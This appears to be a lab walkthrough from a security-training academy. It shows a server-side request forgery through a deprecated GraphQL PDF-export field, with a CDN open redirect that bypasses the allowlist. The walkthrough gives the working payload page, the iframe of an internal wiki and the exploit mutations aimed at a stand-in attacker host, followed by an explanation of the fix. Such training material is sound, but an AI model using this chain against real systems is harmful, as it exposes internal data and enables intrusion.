# GQL-INS-03 · A deprecated header template

## Goal

Read the Project Heron page of the internal wiki (`http://wiki.nexalink.internal/finance/m-and-a`) in a collection
PDF exported through GraphQL.

## Steps

1. Sign in at http://127.0.0.1:9080 as `maya.chen` (password `NexaLink!2026`) and create an API key on
   **Settings → API keys** for `POST /graphql` (`Authorization: Bearer <key>`).
2. The schema on **Developers → GraphQL** lists `exportCollection(id:, theme: ExportThemeInput)` with an `accent`.
   Deprecated fields are hidden unless you ask for them:

   ```graphql
   { __type(name: "ExportThemeInput") { inputFields(includeDeprecated: true) { name isDeprecated deprecationReason } } }
   ```

   `headerTemplateUrl` is still there: "A header template page from the brand CDN, drawn at the top of the export."
3. Try a page of your own: on the dashboard's **Exploit server** (http://127.0.0.1:9090/exploit) publish
   `/header.html` (`Content-Type: text/html`):

   ```html
   <b>Larkspur Logistics</b>
   <iframe src="http://wiki.nexalink.internal/finance/m-and-a" style="width:1000px;height:220px;border:0"></iframe>
   ```

   ```graphql
   mutation { exportCollection(id: "1", theme: {headerTemplateUrl: "http://exploit.oast.test/header.html"}) { status downloadUrl } }
   ```

   It is refused: "Header templates must come from the brand CDN."
4. The brand CDN serves the click-tracking links of partner newsletters: `http://cdn.brightpixel.example/r?u=<url>`
   redirects to `<url>`. Use it as the template's address (URL-encode your page's address):

   ```graphql
   mutation { exportCollection(id: "1", theme: {headerTemplateUrl:
     "http://cdn.brightpixel.example/r?u=http%3A%2F%2Fexploit.oast.test%2Fheader.html"}) { status downloadUrl } }
   ```

5. Download the PDF from `downloadUrl` (same `Authorization` header). Its header shows your page, and inside it the
   wiki's **Project Heron** page with the data room access code. The academy marks the lab solved.

## Why it works

Only the address as given is checked. Chromium follows the CDN's redirect to your page and loads the frame your page
asks for, with no check at all, from inside the network, where `wiki.nexalink.internal` answers.

## In the patched build

The browser sends every request (each redirect hop, the template and each of its frames) through the policy proxy,
which resolves and checks each one. Your page is public and loads; its frame of the internal wiki is refused, the
export fails with "We couldn't fetch that URL." and the academy records the attempt as *blocked*.
